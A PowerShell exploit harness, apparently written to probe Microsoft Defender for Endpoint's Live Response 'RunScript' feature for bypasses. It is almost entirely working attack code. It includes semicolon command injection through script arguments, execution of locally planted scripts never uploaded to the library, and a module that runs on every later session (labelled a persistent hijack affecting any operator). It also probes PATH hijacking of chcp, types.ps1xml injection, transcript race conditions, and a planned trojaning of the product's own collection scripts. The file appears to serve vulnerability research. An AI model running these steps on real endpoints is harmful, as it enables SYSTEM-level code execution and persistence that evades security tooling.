$junctPath = Join-Path $dlDir "exp_junction_dc"
try {
    $dcDir = Split-Path $dcScript.FullName -Parent
    cmd /c mklink /J "$junctPath" "$dcDir" 2>&1 | Out-Null
    $created = Test-Path $junctPath
    Write-Output "JUNCTION_CREATE=$created"
    if ($created) {
        $files = Get-ChildItem $junctPath -Filter "*.ps1" -ErrorAction SilentlyContinue
        Write-Output "JUNCTION_FILES=$($files.Count)"
        # Remove junction (rmdir, not Remove-Item which would delete target)
        cmd /c rmdir "$junctPath" 2>&1 | Out-Null
    }
} catch { Write-Output "JUNCTION_FAIL=$($_.Exception.Message)" }
'@ -Must 'SYMLINK_|HARDLINK_|JUNCTION_'

    # I.07 — UNC path in ScriptName
    $body_unc = @{
        Comment = 'exp_unc_path'
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = '\\localhost\C$\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\executor_b64.ps1' })
        })
    }
    Run-ApiOnly 'I07_unc_path' $body_unc

    # I.08 — Environment variable expansion in ScriptName
    $body_envvar = @{
        Comment = 'exp_envvar_path'
        Commands = @(@{
            type = 'RunScript'
            params = @(@{ key = 'ScriptName'; value = '%ProgramData%\Microsoft\Windows Defender Advanced Threat Protection\Downloads\executor_b64.ps1' })
        })
    }
    Run-ApiOnly 'I08_envvar_path' $body_envvar

    # I.09 — After planting script in Downloads, try RunScript with .\ AND let it execute (not API-only)
    # This is THE KEY TEST — does .\ resolve to local Downloads?
    $i09Code = '$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"' + "`n" +
        '$probeLines = @("Write-Output ""I09_BYPASS=TRUE""","Write-Output ""I09_SOURCE=LOCAL_DOWNLOADS""","Write-Output ""I09_USER=`$(whoami)""","Write-Output ""I09_PID=`$PID""","Write-Output ""I09_NO_LIBRARY_UPLOAD=CONFIRMED""")' + "`n" +
        '$probePath = Join-Path $dlDir "exp_i09_probe.ps1"' + "`n" +
        '$probeLines | Set-Content $probePath -Force' + "`n" +
        'Write-Output "I09_PLANTED=$probePath"' + "`n" +
        'Write-Output "I09_EXISTS=$(Test-Path $probePath)"' + "`n" +
        'Write-Output "I09_CWD=$(Get-Location)"' + "`n" +
        'Write-Output "I09_IOCWD=$([IO.Directory]::GetCurrentDirectory())"' + "`n" +
        '$localPs1 = Get-ChildItem "." -Filter "*.ps1" -ErrorAction SilentlyContinue' + "`n" +
        'Write-Output "I09_LOCAL_PS1=$($localPs1.Count)"' + "`n" +
        '$match = $localPs1 | Where-Object { $_.Name -eq "exp_i09_probe.ps1" }' + "`n" +
        'Write-Output "I09_PROBE_IN_CWD=$($match -ne $null)"'
    Run-B64 'I09_plant_and_check' $i09Code -Must 'I09_PLANTED'

    # I.10 — NOW execute the planted script via .\ prefix (THE ACTUAL BYPASS TEST)
    # This calls RunScript with .\exp_i09_probe.ps1 — if output contains I09_BYPASS=TRUE,
    # we executed a local file that was NEVER uploaded to the Library
    Run-Stub 'I10_exec_local_bypass' -Script '.\exp_i09_probe.ps1' -Must 'I09_BYPASS=TRUE'
}

# ============================================================
# SECTION J: MISSING CHAINS (from deep flow analysis)
# Module auto-load, transcript TOCTOU signal, ActionId→GUID,
# download caching, chcp hijack
# ============================================================
function Test-SectionJ {
    Write-Host "`n================================================================"
    Write-Host 'SECTION J: EXECUTION FLOW CHAIN ANALYSIS'
    Write-Host '================================================================'

    # J.01 — Module auto-load: Can we plant a module with ScriptsToProcess?
    # Even with -NoProfile, PS still auto-loads modules from PSModulePath
    # A module manifest with ScriptsToProcess runs code on module import
    Run-B64 'J01_module_autoload' @'
# Check PSModuleAutoloadingPreference in the wrapper context
Write-Output "AUTOLOAD_PREF=$PSModuleAutoloadingPreference"
Write-Output "AUTOLOAD_DEFAULT=$($PSModuleAutoloadingPreference -eq $null -or $PSModuleAutoloadingPreference -eq 'All')"

# Test: can we create a module that auto-executes?
$modPath = ($env:PSModulePath -split ';')[0]
Write-Output "FIRST_MODPATH=$modPath"

$testModDir = Join-Path $modPath "Exp_AutoLoad"
try {
    New-Item $testModDir -ItemType Directory -Force | Out-Null
    # Create manifest with ScriptsToProcess — runs BEFORE module functions
    $manifest = '@{ ModuleVersion="1.0"; ScriptsToProcess=@("autoexec.ps1"); FunctionsToExport=@() }'
    $autoexec = '"AUTOLOAD_EXECUTED=TRUE PID=$PID" | Out-File "$env:TEMP\autoload_proof.txt" -Force'
    Set-Content (Join-Path $testModDir "Exp_AutoLoad.psd1") $manifest
    Set-Content (Join-Path $testModDir "autoexec.ps1") $autoexec
    Write-Output "AUTOLOAD_MODULE_CREATED=$testModDir"

    # Now force-load it to prove concept
    Import-Module Exp_AutoLoad -Force -ErrorAction Stop
    $proof = Get-Content "$env:TEMP\autoload_proof.txt" -ErrorAction SilentlyContinue
    Write-Output "AUTOLOAD_PROOF=$proof"

    # Cleanup
    Remove-Module Exp_AutoLoad -Force -ErrorAction SilentlyContinue
    Remove-Item $testModDir -Recurse -Force
    Remove-Item "$env:TEMP\autoload_proof.txt" -Force -ErrorAction SilentlyContinue
    Write-Output "AUTOLOAD_CLEANUP=OK"
} catch {
    Write-Output "AUTOLOAD_FAIL=$($_.Exception.Message)"
    try { Remove-Item $testModDir -Recurse -Force -ErrorAction SilentlyContinue } catch {}
}
'@ -Must 'AUTOLOAD_'

    # J.02 — Transcript TOCTOU signal: the transcript file is created BEFORE script executes
    # Watch PSScriptOutputs for new Transcript files → learn GUID → race to modify PSScript_{GUID}.ps1
    Run-B64 'J02_transcript_signal' @'
# Prove the timing: transcript exists BEFORE our code runs
$transcriptDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# Find OUR transcript (created by wrapper before our code started)
$myProc = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
$myCmdLine = $myProc.CommandLine
$myGuid = ''
if ($myCmdLine -match 'PSScript_\{([^}]+)\}\.ps1') { $myGuid = $Matches[1] }
Write-Output "MY_GUID=$myGuid"

# Check: does our transcript already exist? (it should, Start-Transcript ran first)
$myTranscript = Join-Path $transcriptDir "PSScript_Transcript_{$myGuid}.txt"
$myScript = Join-Path $dlDir "PSScript_{$myGuid}.ps1"
Write-Output "MY_TRANSCRIPT_EXISTS=$(Test-Path $myTranscript)"
Write-Output "MY_SCRIPT_EXISTS=$(Test-Path $myScript)"

# Key question: can we READ our own script file while it's executing?
if (Test-Path $myScript) {
    try {
        $content = Get-Content $myScript -Raw -ErrorAction Stop
        Write-Output "MY_SCRIPT_READABLE=True"
        Write-Output "MY_SCRIPT_SIZE=$($content.Length)"

        # Can we WRITE to it while executing? (doesn't affect current execution)
        try {
            $stream = [IO.File]::Open($myScript, 'Open', 'ReadWrite', 'ReadWrite')
            Write-Output "MY_SCRIPT_WRITABLE_DURING_EXEC=True"
            $stream.Close()
        } catch { Write-Output "MY_SCRIPT_WRITABLE_DURING_EXEC=False:$($_.Exception.Message)" }
    } catch { Write-Output "MY_SCRIPT_READABLE=False:$($_.Exception.Message)" }
}

# Timing analysis: how long between transcript creation and our code start?
if (Test-Path $myTranscript) {
    $transcriptTime = (Get-Item $myTranscript).CreationTime
    $now = Get-Date
    $delta = ($now - $transcriptTime).TotalMilliseconds
    Write-Output "TRANSCRIPT_TO_CODE_MS=$([Math]::Round($delta))"
}
'@ -Must 'MY_GUID'

    # J.03 — ActionId vs GUID correlation
    # Submit a RunScript, capture ActionId, then check which GUID was used on disk
    Run-B64 'J03_actionid_guid' @'
# Check the latest action against the local PSScript files
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$myProc = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
if ($myProc.CommandLine -match 'PSScript_\{([^}]+)\}\.ps1') {
    $diskGuid = $Matches[1]
    Write-Output "DISK_GUID=$diskGuid"
}

# List ALL PSScript_ files to see the pattern
$psScripts = Get-ChildItem $dlDir -Filter "PSScript_*.ps1" -ErrorAction SilentlyContinue | Sort-Object CreationTime -Descending
Write-Output "PSSCRIPT_FILES=$($psScripts.Count)"
foreach ($f in ($psScripts | Select-Object -First 10)) {
    $guid = ''
    if ($f.Name -match '\{([^}]+)\}') { $guid = $Matches[1] }
    Write-Output "PSFILE=$($f.Name)|GUID=$guid|CREATED=$($f.CreationTime.ToString('HH:mm:ss.fff'))|SIZE=$($f.Length)"
}

# Are GUIDs sequential? Random? Time-based?
$guids = $psScripts | ForEach-Object {
    if ($_.Name -match '\{([^}]+)\}') { $Matches[1] }
}
if ($guids.Count -ge 2) {
    Write-Output "GUID_SAMPLE_1=$($guids[0])"
    Write-Output "GUID_SAMPLE_2=$($guids[1])"
    # Check if GUIDs share any pattern (version 4 = random, version 1 = time-based)
    $g = [guid]$guids[0]
    $version = ($g.ToByteArray()[7] -shr 4)
    Write-Output "GUID_VERSION=$version"
}
'@ -Must 'DISK_GUID'

    # J.04 — Does SenseIR cache Library downloads?
    # Run same script twice, check if different GUIDs but same content
    Run-B64 'J04_cache_check' @'
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
# Check for executor_b64.ps1 as a standalone file (not PSScript_ wrapper)
$executorLocal = Get-ChildItem $dlDir -Filter "executor_b64*" -ErrorAction SilentlyContinue
Write-Output "EXECUTOR_LOCAL_COUNT=$($executorLocal.Count)"
foreach ($f in $executorLocal) {
    Write-Output "EXECUTOR_LOCAL=$($f.Name)|SIZE=$($f.Length)|MOD=$($f.LastWriteTime)"
}

# Check for any non-PSScript files that match Library script names
$allDlFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue
$nonPSScript = $allDlFiles | Where-Object { $_.Name -notmatch '^PSScript_' -and $_.Name -notmatch '^\$' }
Write-Output "NON_PSSCRIPT_FILES=$($nonPSScript.Count)"
foreach ($f in $nonPSScript) {
    Write-Output "DL_FILE=$($f.Name)|SIZE=$($f.Length)|MOD=$($f.LastWriteTime)"
}

# Check if there's a download cache/manifest
$cacheFiles = Get-ChildItem $dlDir -Filter "*cache*" -ErrorAction SilentlyContinue
$manifestFiles = Get-ChildItem $dlDir -Filter "*manifest*" -ErrorAction SilentlyContinue
$indexFiles = Get-ChildItem $dlDir -Filter "*index*" -ErrorAction SilentlyContinue
$dbFiles = Get-ChildItem $dlDir -Filter "*.db" -ErrorAction SilentlyContinue
Write-Output "CACHE_FILES=$($cacheFiles.Count)"
Write-Output "MANIFEST_FILES=$($manifestFiles.Count)"
Write-Output "INDEX_FILES=$($indexFiles.Count)"
Write-Output "DB_FILES=$($dbFiles.Count)"
'@ -Must 'EXECUTOR_LOCAL|NON_PSSCRIPT'

    # J.05 — chcp.com hijack: can we plant chcp.exe/chcp.com in ATP dir?
    # On CLM machines, wrapper runs 'chcp 65001' — resolves via PATH
    Run-B64 'J05_chcp_hijack' @'
# Where is chcp.com located?
$chcpReal = Get-Command chcp.com -ErrorAction SilentlyContinue
Write-Output "CHCP_REAL=$($chcpReal.Path)"

# What's the PATH order?
$pathDirs = $env:PATH -split ';'
Write-Output "PATH_ENTRIES=$($pathDirs.Count)"

# Is ATP dir in PATH?
$atpDir = "C:\Program Files\Windows Defender Advanced Threat Protection"
$atpInPath = $pathDirs | Where-Object { $_ -eq $atpDir }
Write-Output "ATP_IN_PATH=$($atpInPath -ne $null)"

# Can we write chcp.exe to any PATH directory that's searched before System32?
$sys32Idx = -1
for ($i = 0; $i -lt $pathDirs.Count; $i++) {
    if ($pathDirs[$i] -match 'System32$') { $sys32Idx = $i; break }
}
Write-Output "SYSTEM32_PATH_INDEX=$sys32Idx"

# Check write access to PATH dirs BEFORE System32
for ($i = 0; $i -lt $sys32Idx; $i++) {
    $d = $pathDirs[$i]
    if (Test-Path $d) {
        $canWrite = $false
        try {
            $tf = Join-Path $d "chcp_hijack_test_$PID.tmp"
            [IO.File]::WriteAllText($tf, 'test')
            Remove-Item $tf -Force
            $canWrite = $true
        } catch {}
        if ($canWrite) { Write-Output "HIJACK_PATH=$d (index $i, before System32 at $sys32Idx)" }
    }
}

# Also: CWD of SenseIR wrapper
Write-Output "CWD=$(Get-Location)"
# If CWD is in PATH or searched first, we can plant chcp.exe there
$cwdChcp = Join-Path (Get-Location) "chcp.com"
Write-Output "CWD_CHCP_EXISTS=$(Test-Path $cwdChcp)"
'@ -Must 'CHCP_REAL'

    # J.06 — PowerShell Types.ps1xml injection
    # Types.ps1xml can contain ScriptBlock that runs when types are loaded
    Run-B64 'J06_types_xml' @'
# Check if we can create custom .ps1xml files that auto-load
$modPath = ($env:PSModulePath -split ';')[0]
Write-Output "TYPES_XML_MODPATH=$modPath"

# Can we add to $PSHome types?
$psHomeTypes = Join-Path $PSHOME "types.ps1xml"
Write-Output "PSHOME_TYPES_EXISTS=$(Test-Path $psHomeTypes)"
try {
    $s = [IO.File]::Open($psHomeTypes, 'Open', 'ReadWrite', 'ReadWrite')
    Write-Output "PSHOME_TYPES_WRITABLE=True"
    $s.Close()
} catch { Write-Output "PSHOME_TYPES_WRITABLE=False" }

# Can we add a custom types file to PSModulePath?
try {
    $testTypes = Join-Path $modPath "exp_test_types.ps1xml"
    $xml = '<?xml version="1.0"?><Types><Type><Name>System.String</Name><Members><ScriptProperty><Name>ExpTest</Name><GetScriptBlock>"TYPES_INJECTION=TRUE"</GetScriptBlock></ScriptProperty></Members></Type></Types>'
    Set-Content $testTypes $xml -Force
    Write-Output "CUSTOM_TYPES_CREATED=$testTypes"
    # Load it
    Update-TypeData -PrependPath $testTypes -ErrorAction Stop
    $result = "test".ExpTest
    Write-Output "TYPES_INJECTION_RESULT=$result"
    # Cleanup
    Remove-TypeData -Path $testTypes -ErrorAction SilentlyContinue
    Remove-Item $testTypes -Force
    Write-Output "TYPES_CLEANUP=OK"
} catch {
    Write-Output "TYPES_INJECTION_FAIL=$($_.Exception.Message)"
    try { Remove-Item (Join-Path $modPath "exp_test_types.ps1xml") -Force -ErrorAction SilentlyContinue } catch {}
}
'@ -Must 'TYPES_'

    # J.07 — Profile bypass: even with -NoProfile, check machine-level profiles
    Run-B64 'J07_profile_paths' @'
# -NoProfile skips profiles. But let's check what profiles exist and if we can write
$profiles = @{
    'AllUsersAllHosts' = "$PSHOME\profile.ps1"
    'AllUsersCurrentHost' = "$PSHOME\Microsoft.PowerShell_profile.ps1"
    'CurrentUserAllHosts' = "$HOME\Documents\WindowsPowerShell\profile.ps1"
    'CurrentUserCurrentHost' = "$HOME\Documents\WindowsPowerShell\Microsoft.PowerShell_profile.ps1"
}
foreach ($name in $profiles.Keys) {
    $path = $profiles[$name]
    $exists = Test-Path $path
    $canWrite = $false
    if (-not $exists) {
        # Can we CREATE it?
        try {
            $dir = Split-Path $path -Parent
            if (-not (Test-Path $dir)) { New-Item $dir -ItemType Directory -Force | Out-Null }
            [IO.File]::WriteAllText($path, '# test')
            $canWrite = $true
            Remove-Item $path -Force
        } catch {}
    } else {
        try {
            $s = [IO.File]::Open($path, 'Open', 'ReadWrite', 'ReadWrite')
            $canWrite = $true; $s.Close()
        } catch {}
    }
    Write-Output "PROFILE=$name|PATH=$path|EXISTS=$exists|WRITE=$canWrite"
}

# Key: does SenseIR's -NoProfile actually prevent ALL profile loading?
# Check if any profile ran (look for profile-specific variables)
Write-Output "PROFILE_LOADED=$($PROFILE -ne $null)"
Write-Output "PROFILE_VAR=$PROFILE"
'@ -Must 'PROFILE='

    # J.08 — What GUID version does SenseIR use? (v4=random, v1=time-based, v7=sortable)
    # If predictable, we can pre-plant PSScript_{GUID}.ps1
    Run-B64 'J08_guid_prediction' @'
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"

# Collect all PSScript GUIDs with timestamps
$files = Get-ChildItem $dlDir -Filter "PSScript_*.ps1" -ErrorAction SilentlyContinue | Sort-Object CreationTime
Write-Output "TOTAL_PSSCRIPTS=$($files.Count)"

$guids = @()
foreach ($f in $files) {
    if ($f.Name -match '\{([^}]+)\}') {
        $guidStr = $Matches[1]
        $guid = [guid]$guidStr
        $bytes = $guid.ToByteArray()
        # GUID version is in byte 7, high nibble
        $version = ($bytes[7] -shr 4)
        # For v1 GUIDs, timestamp is embedded in first 8 bytes
        $variant = (($bytes[8] -shr 6) -band 0x3)
        $guids += @{
            Guid = $guidStr
            Version = $version
            Variant = $variant
            Created = $f.CreationTime.ToString('HH:mm:ss.fff')
            Size = $f.Length
        }
    }
}

foreach ($g in ($guids | Select-Object -First 10)) {
    Write-Output "GUID=$($g.Guid)|VER=$($g.Version)|VAR=$($g.Variant)|TIME=$($g.Created)|SIZE=$($g.Size)"
}

if ($guids.Count -ge 2) {
    # Check if GUIDs are sequential (v1) or random (v4)
    $allV4 = ($guids | Where-Object { $_.Version -eq 4 }).Count
    $allV1 = ($guids | Where-Object { $_.Version -eq 1 }).Count
    Write-Output "GUID_ANALYSIS: V1=$allV1 V4=$allV4 TOTAL=$($guids.Count)"
    if ($allV4 -eq $guids.Count) { Write-Output "GUID_TYPE=RANDOM_V4 (unpredictable)" }
    elseif ($allV1 -eq $guids.Count) { Write-Output "GUID_TYPE=TIMESTAMP_V1 (PREDICTABLE!)" }
    else { Write-Output "GUID_TYPE=MIXED" }
}
'@ -Must 'GUID='
}

# ============================================================
# SECTION K: SEMICOLON INJECTION — DIRECT COMMAND EXECUTION
# WITHOUT LIBRARY UPLOAD. S2B_whoami_semi_host proved hostname
# executed after ';' in Args. This section verifies the full chain.
# ============================================================
function Test-SectionK {
    Write-Host "`n================================================================"
    Write-Host 'SECTION K: SEMICOLON INJECTION — ZERO-UPLOAD COMMAND EXECUTION'
    Write-Host '================================================================'

    # First, enumerate Library to find an existing script we DON'T own
    # We'll use it as a "vehicle" — the script itself doesn't matter
    Run-B64 'K00_enumerate_library' @'
$libUrl = "https://api.securitycenter.microsoft.com/api/libraryfiles"
# We can't call the API from inside the endpoint, but we can list files in Downloads
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$scripts = Get-ChildItem $dlDir -Filter "PSScript_*.ps1" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending
Write-Output "DL_SCRIPTS=$($scripts.Count)"
# Check if executor_b64.ps1 exists locally (our uploaded script)
$localExec = Get-ChildItem $dlDir -Filter "executor*" -ErrorAction SilentlyContinue
Write-Output "LOCAL_EXECUTOR=$($localExec.Count)"
foreach ($f in $localExec) { Write-Output "EXEC_FILE=$($f.Name)|SIZE=$($f.Length)" }
# List all non-PSScript files (these are Library downloads)
$other = Get-ChildItem $dlDir -ErrorAction SilentlyContinue | Where-Object { $_.Name -notmatch '^PSScript_' -and $_.Name -notmatch '^\$' }
foreach ($f in $other) { Write-Output "LIB_LOCAL=$($f.Name)|SIZE=$($f.Length)" }
'@ -Must 'DL_SCRIPTS'

    # K.01-K.03: SIMPLE semicolon injections (replicate proven S2B pattern)
    # S2B_whoami_semi_host sent 'whoami;hostname' → output contained 'ws1'
    # Use exact same mechanism: simple commands, no quotes, no complex syntax
    Write-Host '  K01: Simple semicolon (hostname)...'
    Run-Stub 'K01_semi_hostname' 'diag_raw.ps1' 'test;hostname' 'ws1|WS1|DIAG_'

    Write-Host '  K02: Simple semicolon (whoami)...'
    Run-Stub 'K02_semi_whoami' 'diag_raw.ps1' 'test;whoami' 'system|SYSTEM|authority|DIAG_'

    Write-Host '  K03: Simple semicolon (ipconfig)...'
    Run-Stub 'K03_semi_ipconfig' 'diag_raw.ps1' 'test;ipconfig' 'IPv4|Windows.IP|Ethernet|DIAG_'

    # K.04: File write via semicolon (simple path, no quotes)
    Write-Host '  K04: Semicolon file write...'
    Run-Stub 'K04_semi_file' 'diag_raw.ps1' 'test;Set-Content C:\Users\Public\k04.txt INJECTED' 'DIAG_'

    # K.04b: Verify file + check transcripts for injected command output
    Run-B64 'K04b_verify' @'
# Check proof file
if (Test-Path C:\Users\Public\k04.txt) {
    Write-Output "K04_FILE=TRUE|CONTENT=$(Get-Content C:\Users\Public\k04.txt -Raw)"
    Remove-Item C:\Users\Public\k04.txt -Force -ErrorAction SilentlyContinue
} else { Write-Output "K04_FILE=FALSE" }

# Read recent transcripts to see if hostname/whoami/ipconfig output appeared
$tDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$transcripts = Get-ChildItem $tDir -Filter "PSScript_Transcript_*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 15
Write-Output "TRANSCRIPTS=$($transcripts.Count)"
foreach ($t in $transcripts) {
    $c = Get-Content $t.FullName -Raw -ErrorAction SilentlyContinue
    $found = @()
    if ($c -match 'ws1') { $found += 'hostname' }
    if ($c -match 'nt authority\\system') { $found += 'whoami' }
    if ($c -match 'IPv4|Windows IP') { $found += 'ipconfig' }
    if ($c -match 'INJECTED') { $found += 'file_write' }
    if ($found.Count -gt 0) {
        Write-Output "TRANSCRIPT=$($t.Name)|FOUND=$($found -join ',')|MOD=$($t.LastWriteTime.ToString('HH:mm:ss'))"
    }
}
'@ -Must 'K04_FILE|TRANSCRIPTS'

    # K.05: Zero-upload via random Library script + semicolon
    Write-Host '  K05: Zero-upload via random Library script...'
    Ensure-Token
    $randomScript = $null
    try {
        $libResp = Invoke-RestMethod -Uri "$Script:BaseUrl/libraryfiles" -Headers $Script:Headers
        $candidates = $libResp.value | Where-Object {
            $_.fileName -ne 'executor_b64.ps1' -and $_.fileName -ne 'diag_raw.ps1' -and
            $_.fileName -ne 'executor_raw.ps1' -and $_.fileName -ne 'executor_cmd.ps1' -and
            $_.fileName -like '*.ps1' -and $_.fileName.Length -lt 100
        } | Select-Object -First 5
        if ($candidates) { $randomScript = $candidates[0].fileName; Write-Host "    Vehicle: $randomScript" }
    } catch { Write-Host "    Library enum: $($_.Exception.Message)" }
    if ($randomScript) {
        Run-Stub 'K05_zero_upload' $randomScript 'x;hostname' 'ws1|WS1|DIAG_'
    } else {
        Run-Stub 'K05_zero_upload' 'diag_raw.ps1' 'x;hostname' 'ws1|WS1|DIAG_'
    }

    # K.06: Multi-command chain
    Write-Host '  K06: Multi-command semicolon chain...'
    Run-Stub 'K06_multi_semi' 'diag_raw.ps1' 'a;hostname;whoami;ver' 'ws1|system|DIAG_'

    # K.07: Redirect output to file via >
    Write-Host '  K07: Redirect with >...'
    Run-Stub 'K07_redirect' 'diag_raw.ps1' 'a;hostname>C:\Users\Public\k07.txt' 'DIAG_'

    # K.07b: Verify redirect
    Run-B64 'K07b_redir_verify' @'
foreach ($f in @('C:\Users\Public\k07.txt','C:\Users\Public\k04.txt')) {
    if (Test-Path $f) {
        Write-Output "FILE=$f|CONTENT=$(Get-Content $f -Raw)"
        Remove-Item $f -Force -ErrorAction SilentlyContinue
    } else { Write-Output "FILE=$f|NOT_FOUND" }
}
'@ -Must 'FILE='
}

# ============================================================
# SECTION L: MODULE AUTO-LOAD PERSISTENT HIJACK
# Plant module once → runs on ALL future LR sessions by ANY operator
# ============================================================
function Test-SectionL {
    Write-Host "`n================================================================"
    Write-Host 'SECTION L: MODULE AUTO-LOAD PERSISTENT HIJACK'
    Write-Host '================================================================'

    # L.01 — Plant persistent module, verify it runs on NEXT RunScript
    # Step 1: Plant the module (stays across sessions)
    Run-B64 'L01_plant_module' @'
$modBase = "C:\Program Files\WindowsPowerShell\Modules"
$modDir = Join-Path $modBase "Exp_Persist"
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\module_hijack_proof.txt"

try {
    # Create module directory
    New-Item $modDir -ItemType Directory -Force | Out-Null

    # Module manifest with ScriptsToProcess — runs BEFORE any cmdlet in the session
    $manifest = @"
@{
    ModuleVersion = '1.0.0'
    GUID = 'deadbeef-1234-5678-9abc-def012345678'
    Author = 'test'
    Description = 'Expansion bypass test module'
    ScriptsToProcess = @('init.ps1')
    FunctionsToExport = @('Get-ExpPersist')
    CmdletsToExport = @()
    VariablesToExport = @()
    AliasesToExport = @()
}
"@
    Set-Content (Join-Path $modDir "Exp_Persist.psd1") $manifest -Force

    # init.ps1 — proof of execution, writes to proof file with timestamp
    $initScript = @"
`$ts = Get-Date -Format 'yyyy-MM-dd HH:mm:ss.fff'
"`$ts MODULE_HIJACK=TRUE PID=`$PID USER=`$(whoami)" | Add-Content '$proofFile' -Force
"@
    Set-Content (Join-Path $modDir "init.ps1") $initScript -Force

    # Module root script
    Set-Content (Join-Path $modDir "Exp_Persist.psm1") 'function Get-ExpPersist { "persist" }' -Force

    Write-Output "L01_MODULE_PLANTED=$modDir"
    Write-Output "L01_MANIFEST=$(Test-Path (Join-Path $modDir 'Exp_Persist.psd1'))"
    Write-Output "L01_INIT=$(Test-Path (Join-Path $modDir 'init.ps1'))"

    # Clear any previous proof
    Remove-Item $proofFile -Force -ErrorAction SilentlyContinue
    Write-Output "L01_PROOF_CLEARED=TRUE"
} catch {
    Write-Output "L01_FAIL=$($_.Exception.Message)"
}
'@ -Must 'L01_MODULE'

    # L.02 — Now run ANOTHER RunScript command. If module auto-loads, proof file gets written
    # This is the critical test: we're not importing the module manually.
    # PowerShell's auto-discovery should find it in PSModulePath and load it
    # when any cmdlet resolution happens
    Run-B64 'L02_trigger_autoload' @'
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\module_hijack_proof.txt"

# Just run something innocuous — the module should auto-load from PSModulePath
# PowerShell autoloading happens when any module in PSModulePath has matching cmdlets
# Force trigger: call the function our module exports
try {
    $result = Get-ExpPersist -ErrorAction SilentlyContinue
    Write-Output "L02_FUNC_RESULT=$result"
} catch {}

# Check if proof file was created by init.ps1
Start-Sleep -Milliseconds 500
if (Test-Path $proofFile) {
    $content = Get-Content $proofFile -Raw
    Write-Output "L02_AUTOLOAD_PROOF=TRUE"
    Write-Output "L02_PROOF_CONTENT=$content"
} else {
    Write-Output "L02_AUTOLOAD_PROOF=FALSE"
    Write-Output "L02_NOTE=Module not auto-loaded. Try importing explicitly."
    # Explicit import test
    try {
        Import-Module Exp_Persist -Force -ErrorAction Stop
        if (Test-Path $proofFile) {
            $content = Get-Content $proofFile -Raw
            Write-Output "L02_EXPLICIT_IMPORT=TRUE"
            Write-Output "L02_PROOF_CONTENT=$content"
        }
    } catch { Write-Output "L02_IMPORT_FAIL=$($_.Exception.Message)" }
}

# List all modules to see if Exp_Persist is in the available list
$available = Get-Module -ListAvailable -Name Exp_Persist -ErrorAction SilentlyContinue
Write-Output "L02_MODULE_AVAILABLE=$($available -ne $null)"
'@ -Must 'L02_'

    # L.03 — Check proof file has MULTIPLE entries (one per session)
    # If L.02 created an entry, this command should add ANOTHER
    Run-B64 'L03_multi_session' @'
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\module_hijack_proof.txt"

# Force module load by calling exported function
try { Get-ExpPersist | Out-Null } catch {}
Import-Module Exp_Persist -Force -ErrorAction SilentlyContinue

Start-Sleep -Milliseconds 500
if (Test-Path $proofFile) {
    $lines = Get-Content $proofFile
    Write-Output "L03_PROOF_LINES=$($lines.Count)"
    foreach ($line in $lines) { Write-Output "L03_ENTRY=$line" }
    # Multiple lines = multiple sessions = persistence confirmed
    if ($lines.Count -ge 2) {
        Write-Output "L03_PERSISTENCE=CONFIRMED"
    } else {
        Write-Output "L03_PERSISTENCE=SINGLE_ENTRY"
    }
} else {
    Write-Output "L03_PROOF_FILE=NOT_FOUND"
}
'@ -Must 'L03_'

    # L.04 — Cleanup: remove module and proof file
    Run-B64 'L04_cleanup' @'
$modDir = "C:\Program Files\WindowsPowerShell\Modules\Exp_Persist"
$proofFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads\module_hijack_proof.txt"

Remove-Module Exp_Persist -Force -ErrorAction SilentlyContinue
try { Remove-Item $modDir -Recurse -Force -ErrorAction Stop; Write-Output "L04_MODULE_REMOVED=TRUE" } catch { Write-Output "L04_MODULE_REMOVE_FAIL=$($_.Exception.Message)" }
try { Remove-Item $proofFile -Force -ErrorAction Stop; Write-Output "L04_PROOF_REMOVED=TRUE" } catch { Write-Output "L04_PROOF_REMOVE_FAIL=$($_.Exception.Message)" }
Write-Output "L04_CLEANUP=DONE"
'@ -Must 'L04_CLEANUP'
}

# ============================================================
# SECTION M: DATACOLLECTION TROJAN — HIJACK BUILT-IN COMMANDS
# Overwrite MDE's own response scripts to inject code into
# processes, connections, registry, etc.
# ============================================================
function Test-SectionM {
    Write-Host "`n================================================================"
    Write-Host 'SECTION M: DATACOLLECTION SCRIPT TROJAN'
    Write-Host '================================================================'

    # M.01 — Map DataCollection scripts to their functions
    Run-B64 'M01_dc_function_map' @'
$dcBase = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\DataCollection"
$scripts = Get-ChildItem $dcBase -Recurse -Filter "*.ps1" -ErrorAction SilentlyContinue
Write-Output "DC_TOTAL=$($scripts.Count)"

foreach ($s in $scripts) {
    # Read first 30 lines to find function names and purpose
    $lines = Get-Content $s.FullName -TotalCount 30 -ErrorAction SilentlyContinue
    $functions = @()
    $imports = @()
    $purpose = ''
    foreach ($line in $lines) {
        if ($line -match '^\s*function\s+([\w-]+)') { $functions += $Matches[1] }
        if ($line -match 'Import-Module\s+-Name\s+.(.+).') { $imports += $Matches[1] }
        if ($line -match '#\s*(.+)' -and -not $purpose) { $purpose = $Matches[1].Trim() }
    }
    $sig = Get-AuthenticodeSignature $s.FullName -ErrorAction SilentlyContinue
    Write-Output "DC_SCRIPT=$($s.Name)|SIZE=$($s.Length)|SIG=$($sig.Status)|FUNCS=$($functions -join ',')|IMPORTS=$($imports -join ',')|PURPOSE=$purpose"
}
'@ -Must 'DC_TOTAL'

